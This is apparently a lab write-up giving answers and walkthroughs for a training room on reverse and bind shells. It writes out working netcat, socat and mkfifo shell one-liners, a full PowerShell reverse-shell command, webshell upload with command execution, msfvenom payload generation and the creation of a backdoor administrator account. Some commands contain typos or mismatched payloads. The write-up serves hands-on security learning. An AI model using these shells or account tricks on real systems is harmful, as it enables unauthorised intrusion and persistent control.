# What is a shell?
## Read and understand the introduction
**No answer needed**

# Tools
## Read the above and check out the links!
**No answer needed**

# Types of Shell
## Which type of shell connects back to a listening port on your computer, Reverse (R) or Bind (B)?
**R**

## You have injected malicious shell code into a website. Is the shell you receive likely to be interactive? (Y or N)
**N**

## When using a bind shell, would you execute a listener on the Attacker (A) or the Target (T)?
**T**

# Netcat
## Which option tells netcat to listen?
**-l**

## How would you connect to a bind shell on the IP address: 10.10.10.11 with port 8080?
**nc 10.10.10.11 8080**

# Netcat Shell Stabilisation
## How would you change your terminal size to have 238 columns?
**stty cols 238**

## What is the syntax for setting up a Python3 webserver on port 80?
**sudo python3 -m http.server 80**

# Socat
## How would we get socat to listen on TCP port 8080?
**tcp-l:8080**

# Socat Encrypted Shells
## What is the syntax for setting up an OPENSSL-LISTENER using the tty technique from the previous task? Use port 53, and a PEM file called "encrypt.pem"
**socat OPENSSL-LISTEN:53,cert=encrypt.pem,verify=0 FILE:`tty`,raw,echo=0**

## If your IP is 10.10.10.5, what syntax would you use to connect back to this listener?
**socat OPENSSL:10.10.10.5:53 EXEC:"bash -li",pty,stderr,sigint,setsid,sane**

# Common Shell Payloads
## What command can be used to create a named pipe in Linux?
**mkfifo**

## Look through the linked Payloads all the Things Reverse Shell Cheatsheet and familiarise yourself with the languages available.
**No answer needed**

# msfvenom
## Generate a staged reverse shell for a 64 bit Windows target, in a .exe format using your TryHackMe tun0 IP address and a chosen port.
**No answer needed**

## Which symbol is used to show that a shell is stageless?
**_**

## What command would you use to generate a staged meterpreter reverse shell for a 64bit Linux target, assuming your own IP was 10.10.10.5, and you were listening on port 443? The format for the shell is elf and the output filename should be shell
**msfvenom -p linux/x86/meterpreter/reverse_tcp -f elf -o shell LHOST=10.10.10.5 LPORT=443**

# Metasploit multi/handler
## What command can be used to start a listener in the background?
**exploit -j**

## If we had just received our tenth reverse shell in the current Metasploit session, what would be the command used to foreground it?
**sessions 10**

# WebShells
## Read the WebShells information.
**No answer needed**

# Next Steps
## Read the above information
**No answer needed**

# Practice and Examples
## Try uploading a webshell to the Linux box, then use the command: nc <LOCAL-IP> <PORT> -e /bin/bash to send a reverse shell back to a waiting listener on your own machine.
Search for a backdoor to upload to the website such as [this one](https://gist.github.com/sente/4dbb2b7bdda2647ba80b). Once uploaded you can access the backdoor by going to `IP/uploads/filename.php`. Append `?cmd=command` to pass a command to the backdoor. Start a listener on your device by using `nc -lnvp PORT` and pass the command `nc DEVICE-IP PORT -e /bin/bash` and you should get a shell on your device.

**No answer needed**

## Navigate to /usr/share/webshells/php/php-reverse-shell.php in Kali and change the IP and port to match your tun0 IP with a custom port. Set up a netcat listener, then upload and activate the shell.
Follow the instructions of the task. Upload the shell on the linux-machine and submit the upload. After the shell is submitted start a listener on your device using `nc -lnvp PORT` and start the shell by clicking on the link given by the machine after submitting the shell. By clicking the link you should get the desired shell.

**No answer needed**

## Log into the Linux machine over SSH using the credentials in task 14. Use the techniques in Task 8 to experiment with bind and reverse netcat shells.
Connect to the ssh-port by using `ssh shell@IP` and the given password. Once logged in you can establish a bind shell using `nc -lnvp PORT -e /bin/bash` or `mkfifo /tmp/f; nc -lvnp PORT < /tmp/f | /bin/sh >/tmp/f 2>&1; rm /tmp/f` and connecting to the shell by using `nc IP PORT`. To establish a reverse shell use `nc -lnvp PORT` on your device and `nc IP PORT -e /bin/bash` or `mkfifo /tmp/f; nc IP PORT < /tmp/f | /bin/sh >/tmp/f 2>&1; rm /tmp/f` on the linux-machine. 

**No answer needed**

## Practice reverse and bind shells using Socat on the Linux machine. Try both the normal and special techniques.
While the ssh-connection is established you can use `sudo socat tcp-l:PORT EXEC:"/bin/bash"` to establish a bind shell on the linux machine. To connect to the shell use `socat tcp:IP:PORT -`. To establish a reverse shell use `sudo socat tcp:IP:PORT EXEC:"/bin/bash"` on the linux-machine and `socat tcp-l:PORT -` on your local machine.
For the special bind shell use `socat tcp-l:PORT EXEC:"bash -li",pty,stderr,sigint,setsid,sane
` on the linux-machine and `socat tcp:IP:PORT -` on your local device. For the reverse shell you have to use `sudo socat tcp:IP:PORT EXEC:"bash -li",pty,stderr,sigint,setsid,sane` on the linux machine and `socat tcp-l:PORT -`on your own device.

**No answer needed**

## Look through [Payloads all the Things](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md) and try some of the other reverse shell techniques. Try to analyse them and see why they work.

**No answer needed**

## Switch to the Windows VM. Try uploading and activating the php-reverse-shell. Does this work?
Enter the IP and upload the reverse-shell we used previously in this task. Submit the shell and start a listener on your device using `nc -lnvp PORT`. Click on the link provided after the submission and you will see that there is an attempt to establish a shell. The shell does not work however.

**No answer needed**

## Upload a webshell on the Windows target and try to obtain a reverse shell using Powershell.
If you are using Kali you can use the php-backdoor located at "/usr/share/webshells/php/simple-backdoor.php". After uploading this webshell you can pass commands to the shell by appending "?cmd=command" to the link provided by the windows-machine after the submission of the shell. By starting a listener using `nc -lnvp PORT` and passing the command `powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("IP",PORT);$s=$client.GetStream();[byte[]]$b=0..65535|%{0};while(($i = $s.Read($b, 0, $b.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0, $i);$sb = (iex $data 2>&1 | Out-String );$sb2=$sb+"PS "+(pwd).Path+"> ";$sbt = ([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length);$s.Flush()};$client.Close()` to the shell you can establish a reverse shell.
_Note: You should encode the command to an URL-encoded format before using the command to make sure the command is used as intended._

**No answer needed**

## The webserver is running with SYSTEM privileges. Create a new user and add it to the "administrators" group, then login over RDP or WinRM.
After your shell is established you can usse `net user NAME PASSWORD /add` to add a new user and `net localgroup Administrators NAME /add` to add the new user to the Administrator-group. On your local device you can use `xfreedp /dynamic-resolution +clipboard /cert:ignore /v:IP /u:NAME /p:'PASSWORD'` to connect to the machine using RDP and the newly created user.

**No answer needed**

## Experiment using socat and netcat to obtain reverse and bind shells on the Windows Target.
After logging in using RDP you can run `nc -lnvp PORT` on your device to start a listener and `nc.exe IP PORT -e "cmd.exe"` on the windows-machine to start a reverse shell. For the bind shell run `nc.exe -l -p PORT -e "cmd.exe"` to start a listener on the windows-machine and `nc IP PORT` on your local device.

To use socat you can run `socat tcp-l:PORT -` on your machine and `socat.exe TCP:IP:PORT EXEC:cmd.exe,pipes' on the windows-machine for a reverse-shell or `socat.exe TCP-L:PORT EXEC:cmd.exe,pipes` on the windows machine and `socat tcp:IP:PORT -` on your local device for the bind-shell.

_Note: If you log in with your newly created account you may have an issue to find netcat or socat. In my case even the `where`-command did not work and I had to locate the executables manually in "C:\Tools\". 

2nd Note: Instead of cmd.exe you can also use powershell.exe to get reverse or bind shells using powershell._

**No answer needed**

## Create a 64bit Windows Meterpreter shell using msfvenom and upload it to the Windows Target. Activate the shell and catch it with multi/handler. Experiment with the features of this shell.
Create a payload using `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=IP LPORT=PORT -f exe > reverse.exe`. Upload the payload and connect to the machine using RDP. Start a listener using the metasploit multi/handler and the "windows/x64/meterpreter/reverse_tcp"-payload. Set the LHOST and the LPORT option and start the listener. Using RDP locate the uploaded executable and start it to get the shell. After the shell is established you can play around with the features.

**No answer needed**

## Create both staged and stageless meterpreter shells for either target. Upload and manually activate them, catching the shell with netcat -- does this work?
To create a stageless reverse shell  use `mfsvenom -p windows/meterpreter_reverse_tcp LHOST=IP LPORT=PORT -f exe > reverse.exe`. Upload the shell to the windows machine. Start a listener using `nc -lnvp PORT`. Use RDP to connect to the machine and execute the shell. You can establish a shell, but 
your commands are not passed through correctly. _Note: Using meterpreter will result in a working shell_.
For the bind shell you can use `msfvenom -p windows/meterpreter_bind_tcp RHOST=IP LPORT=PORT -f exe > bind_shell.exe` to create the payload and upload it to the windows-machine. Use RDP connect to the machine, locate the shell and start the executable. On your device use `nc IP PORT` to connect to the shell. However, the shell has the same issues as the reverse-shell.

**No answer needed**

# Linux Practice Box
## No Answer Required
**No answer needed**

# Windows Practice Box
## No Answer Required 
**No answer needed**

